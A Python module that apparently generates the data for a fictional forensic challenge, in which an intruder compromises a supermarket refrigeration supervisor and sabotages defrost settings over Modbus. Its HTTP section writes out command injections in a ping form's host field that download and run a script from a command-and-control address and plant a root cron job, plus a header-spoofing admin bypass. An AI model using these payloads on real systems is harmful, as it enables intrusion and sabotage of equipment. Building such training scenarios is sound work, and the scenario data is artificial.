"""Single source of truth for the Chambre Froide scenario (fiction only)."""
from datetime import datetime, timedelta, timezone
from urllib.parse import quote

UTC = timezone.utc


def _t(s):
    return datetime.strptime(s, "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=UTC)


# --- hosts -------------------------------------------------------------
SUPERVISOR_IP = "10.20.0.10"
GATEWAY_IP = "10.20.0.20"
ROUTER_IP = "10.20.0.1"
WORKSTATION_IP = "10.20.0.31"
ATTACKER_IP = "203.0.113.66"
C2_IP = "198.51.100.23"
MODBUS_PORT = 502
HTTP_PORT = 80
C2_PORT = 443
UNITS = [1, 2, 3, 4, 5, 6]

MACS = {
    SUPERVISOR_IP: "00:1b:c5:0a:41:10",
    GATEWAY_IP: "00:1b:c5:0a:41:20",
    ROUTER_IP: "b8:69:f4:3c:9e:01",
    WORKSTATION_IP: "3c:52:82:7d:10:31",
}
ROUTER_MAC = MACS[ROUTER_IP]  # every off-LAN peer is seen with the router MAC

# --- capture window ----------------------------------------------------
WINDOW_START = _t("2026-10-11T21:30:00Z")
WINDOW_END = _t("2026-10-11T23:30:00Z")
LOG_TZ_OFFSET = timedelta(hours=2)  # logs on disk are in +0200

# --- registers ---------------------------------------------------------
REG_TEMP = 0x0000
REG_SETPOINT = 0x0001
REG_DEFROST_END = 0x0101
REG_DEFROST_INTERVAL = 0x0102
REG_LABEL = 0x0200
LABEL_REGS = 8
POLL_PERIOD_S = 30

LABELS = {
    1: "LAITAGES",
    2: "CHARCUTERIE",
    3: "TRAITEUR",
    4: "SURGELES-A",
    5: "SURGELES-B",
    6: "FRUITS-LEGUMES",
}
BASE_TEMP = {1: 26, 2: 31, 3: 28, 4: 22, 5: 24, 6: 35}  # x10, +2..+4 C
SETPOINT = 30
OPERATOR_SETPOINT_AFTER = 32
OPERATOR_CHANGE_TS = _t("2026-10-11T21:47:00Z")
OPERATOR_UNIT = 3

# --- sabotage ----------------------------------------------------------
KEY = b"FRIMAS"
ORDER = [4, 1, 6, 2, 5, 3]
FLAG_BYTES = 96
CHUNK = 16
SABOTAGE_START = _t("2026-10-11T22:58:40Z")
SABOTAGE_STEP_S = 4
SABOTAGE_UNIT_TS = {u: SABOTAGE_START + timedelta(seconds=SABOTAGE_STEP_S * i)
                    for i, u in enumerate(ORDER)}
DEFROST_END_SABOTAGE = 400
DEFROST_INTERVAL_SABOTAGE = 1
RISE_SECONDS_PER_UNIT = 10  # +0.1 C every 10 s once a unit is sabotaged
TEMP_CAP = 400

# --- C2 ----------------------------------------------------------------
# (ts, client bytes of app data, server bytes of app data)
C2_FETCHES = [
    (_t("2026-10-11T22:58:22Z"), 180, 5400),   # dropper: curl /u
    (_t("2026-10-11T22:58:35Z"), 180, 3200),   # sync.py first run: GET /p payload
    (_t("2026-10-11T23:04:03Z"), 120, 900),    # cron check-in (minute 4)
    (_t("2026-10-11T23:19:03Z"), 120, 900),    # cron check-in (minute 19)
]
CRON_SCHEDULE = "4,19,34,49 * * * *"
DONE_MARKER = "/var/lib/givrex/.cache/.done"
# sync.py sleeps SABOTAGE_STEP_S after each unit, then drops the marker
SABOTAGE_END = SABOTAGE_START + timedelta(seconds=SABOTAGE_STEP_S * len(ORDER))

# --- HTTP --------------------------------------------------------------
SERVER_HEADER = "Givrex-Boreal-httpd/4.2"
SESSION_COOKIE = "GBSESS=7f3a9c1e22b04d58"
_AGENT_UA = "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
_FORM = "application/x-www-form-urlencoded"

_LOGIN_PAGE = (
    "<html><head><title>Givrex Boreal - Supervision</title></head><body>"
    "<h1>Givrex Boreal</h1><p>Supervision froid - Sup'Altitude Peyrelance</p>"
    "<form method=\"post\" action=\"/login.cgi\">"
    "<input name=\"user\"><input name=\"pass\" type=\"password\">"
    "<input type=\"submit\" value=\"Connexion\"></form></body></html>\n"
)
_ADMIN_PAGE = (
    "<html><head><title>Givrex Boreal - Administration</title></head><body>"
    "<h1>Diagnostic</h1><form method=\"post\" action=\"/cgi-bin/diag.cgi\">"
    "<input type=\"hidden\" name=\"action\" value=\"ping\">"
    "<input name=\"host\" value=\"10.20.0.20\"><input type=\"submit\" value=\"Ping\">"
    "</form></body></html>\n"
)
_PING_OUT = (
    "<html><body><pre>PING 10.20.0.20 (10.20.0.20) 56(84) bytes of data.\n"
    "64 bytes from 10.20.0.20: icmp_seq=1 ttl=64 time=0.412 ms\n"
    "64 bytes from 10.20.0.20: icmp_seq=2 ttl=64 time=0.398 ms\n"
    "--- 10.20.0.20 ping statistics ---\n"
    "2 packets transmitted, 2 received, 0% packet loss\n</pre></body></html>\n"
)
_STATUS_PAGE = (
    "<html><body><h1>Etat des vitrines</h1><table>"
    + "".join(f"<tr><td>{u}</td><td>{LABELS[u]}</td><td>OK</td></tr>" for u in UNITS)
    + "</table></body></html>\n"
)

_CMD1 = ("10.20.0.20;curl -sk https://198.51.100.23/u -o /var/lib/givrex/.cache/sync.py;"
         "python3 /var/lib/givrex/.cache/sync.py")
_CMD2 = ("10.20.0.20;echo '" + CRON_SCHEDULE + " root python3 /var/lib/givrex/.cache/sync.py' "
         "> /etc/cron.d/givrex-sync")


def _req(ts, client, method, path, status, body=None, headers=None, query="",
         response_body="", resp_headers=None, ua=_AGENT_UA):
    h = {"Host": "sv-peyrelance", "User-Agent": ua}
    h.update(headers or {})
    return {"ts": ts, "client": client, "method": method, "path": path,
            "query": query, "status": status, "body": body, "headers": h,
            "response_body": response_body, "resp_headers": resp_headers or {}}


def _build_http():
    reqs = []
    # legit: watchdog health checks from the router every 5 minutes
    t = WINDOW_START + timedelta(seconds=10)
    while t < WINDOW_END:
        reqs.append(_req(t, ROUTER_IP, "GET", "/cgi-bin/health.cgi", 200,
                         response_body="OK\n", ua="givrex-watchdog/1.0"))
        t += timedelta(minutes=5)
    # legit: maintenance from the workstation
    ws_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/115.0"
    for ts, path, body in [("2026-10-11T21:44:12Z", "/index.html", _LOGIN_PAGE),
                           ("2026-10-11T21:44:30Z", "/cgi-bin/status.cgi", _STATUS_PAGE),
                           ("2026-10-11T22:20:05Z", "/cgi-bin/status.cgi", _STATUS_PAGE)]:
        reqs.append(_req(_t(ts), WORKSTATION_IP, "GET", path, 200,
                         response_body=body, ua=ws_ua))
    # attack
    cookie = {"Cookie": SESSION_COOKIE}
    reqs.append(_req(_t("2026-10-11T22:57:41Z"), ATTACKER_IP, "GET", "/login.cgi",
                     200, response_body=_LOGIN_PAGE))
    reqs.append(_req(_t("2026-10-11T22:57:55Z"), ATTACKER_IP, "GET",
                     "/cgi-bin/admin.cgi", 200, query="page=diag",
                     headers={"X-Forwarded-For": "127.0.0.1"},
                     response_body=_ADMIN_PAGE,
                     resp_headers={"Set-Cookie": SESSION_COOKIE + "; Path=/"}))
    reqs.append(_req(_t("2026-10-11T22:58:20Z"), ATTACKER_IP, "POST",
                     "/cgi-bin/diag.cgi", 200,
                     body="action=ping&host=" + quote(_CMD1, safe=""),
                     headers=dict(cookie, **{"Content-Type": _FORM}),
                     response_body=_PING_OUT))
    reqs.append(_req(_t("2026-10-11T22:59:30Z"), ATTACKER_IP, "POST",
                     "/cgi-bin/diag.cgi", 200,
                     body="action=ping&host=" + quote(_CMD2, safe=""),
                     headers=dict(cookie, **{"Content-Type": _FORM}),
                     response_body=_PING_OUT))
    reqs.sort(key=lambda r: r["ts"])
    return reqs


HTTP_REQUESTS = _build_http()
